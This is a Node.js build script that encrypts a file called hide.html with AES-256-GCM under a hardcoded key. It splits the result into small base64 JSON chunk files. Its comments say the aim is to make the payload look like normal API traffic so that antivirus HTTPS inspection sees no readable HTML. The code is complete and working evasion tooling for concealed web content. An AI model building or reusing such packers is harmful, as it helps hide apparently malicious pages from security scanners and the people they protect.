/**
 * build-encrypted.js  v3
 * ══════════════════════════════════════════════════════════════════════
 * AES-256-GCM chunked encryption build script
 *
 * Output layout:
 *   public/payload/
 *     manifest.json        ← IV, algorithm, chunk count, plaintext size
 *     c/
 *       0.json             ← {"i":0,"d":"<base64 chunk>"}
 *       1.json
 *       ...
 *       N.json
 *
 * Each chunk file is ~200 KB of base64 — looks like normal API traffic.
 * No single large file; antivirus HTTPS inspection sees small JSON blobs.
 *
 * Run after every change to hide.html:
 *   node build-encrypted.js
 * ══════════════════════════════════════════════════════════════════════
 */

'use strict';

const fs      = require('fs');
const path    = require('path');
const { webcrypto } = require('crypto');
const { subtle } = webcrypto;
const rndBytes = (buf) => webcrypto.getRandomValues(buf);

// ── CONFIG ────────────────────────────────────────────────────────────
const KEY_HEX        = '7dadb0d0cf05a84ef7ea8defbfb5a0e41aeb6deec4a12150996e39aa9258a3d9';
const SRC_FILE       = path.join(__dirname, 'hide.html');
const OUT_DIR        = path.join(__dirname, 'public', 'payload');
const MANIFEST_FILE  = path.join(OUT_DIR, 'manifest.json');
const CHUNK_DIR      = path.join(OUT_DIR, 'c');
const CHUNK_B64_SIZE = 200000;   // ~200 KB of base64 per chunk file
// ─────────────────────────────────────────────────────────────────────

function hexToBytes(hex) {
  const buf = new Uint8Array(hex.length / 2);
  for (let i = 0; i < buf.length; i++)
    buf[i] = parseInt(hex.slice(i * 2, i * 2 + 2), 16);
  return buf;
}

async function main() {
  // ── 1. Read plaintext ─────────────────────────────────────────────
  console.log('[+] Reading hide.html ...');
  const html    = fs.readFileSync(SRC_FILE, 'utf8');
  const encoded = new TextEncoder().encode(html);
  console.log(`[+] Plaintext : ${(encoded.byteLength / 1024 / 1024).toFixed(2)} MB`);

  // ── 2. Import key ─────────────────────────────────────────────────
  console.log('[+] Importing AES-256-GCM key ...');
  const key = await subtle.importKey(
    'raw', hexToBytes(KEY_HEX),
    { name: 'AES-GCM' }, false, ['encrypt']
  );

  // ── 3. Encrypt ────────────────────────────────────────────────────
  console.log('[+] Generating 96-bit IV ...');
  const iv = rndBytes(new Uint8Array(12));

  console.log('[+] Encrypting (AES-256-GCM, tag=128) ...');
  const cipherBuf = await subtle.encrypt(
    { name: 'AES-GCM', iv, tagLength: 128 }, key, encoded
  );

  // ── 4. Base64-encode entire ciphertext (includes 16-byte auth tag) ─
  const fullB64 = Buffer.from(cipherBuf).toString('base64');
  console.log(`[+] Ciphertext: ${(fullB64.length / 1024 / 1024).toFixed(2)} MB (base64)`);

  // ── 5. Split into chunks ──────────────────────────────────────────
  const chunks = [];
  for (let i = 0; i < fullB64.length; i += CHUNK_B64_SIZE)
    chunks.push(fullB64.slice(i, i + CHUNK_B64_SIZE));

  console.log(`[+] Chunks    : ${chunks.length} × ~${Math.round(CHUNK_B64_SIZE/1024)} KB`);

  // ── 6. Write output files ─────────────────────────────────────────
  if (!fs.existsSync(CHUNK_DIR)) fs.mkdirSync(CHUNK_DIR, { recursive: true });

  // Remove old chunks
  fs.readdirSync(CHUNK_DIR).forEach(f => fs.unlinkSync(path.join(CHUNK_DIR, f)));

  // manifest.json
  const manifest = {
    v    : 2,
    alg  : 'AES-256-GCM',
    iv   : Buffer.from(iv).toString('base64'),
    n    : chunks.length,
    size : encoded.byteLength   // plaintext byte size (for integrity check)
  };
  fs.writeFileSync(MANIFEST_FILE, JSON.stringify(manifest));
  console.log(`[+] Wrote manifest.json`);

  // chunk files: c/0.json … c/N.json
  chunks.forEach((d, i) => {
    fs.writeFileSync(
      path.join(CHUNK_DIR, `${i}.json`),
      JSON.stringify({ i, d })
    );
  });
  console.log(`[+] Wrote ${chunks.length} chunk files → public/payload/c/`);

  // Keep data.json (single-file fallback) for compatibility
  fs.writeFileSync(
    path.join(OUT_DIR, 'data.json'),
    JSON.stringify({ v: 1, alg: 'AES-256-GCM',
      iv: manifest.iv, ct: fullB64 })
  );
  console.log(`[+] Wrote data.json (single-file fallback)`);

  console.log('\n[✓] Done. Network sees ' + chunks.length + ' small JSON blobs — no readable HTML.');
}

main().catch(err => { console.error('FAILED:', err); process.exit(1); });
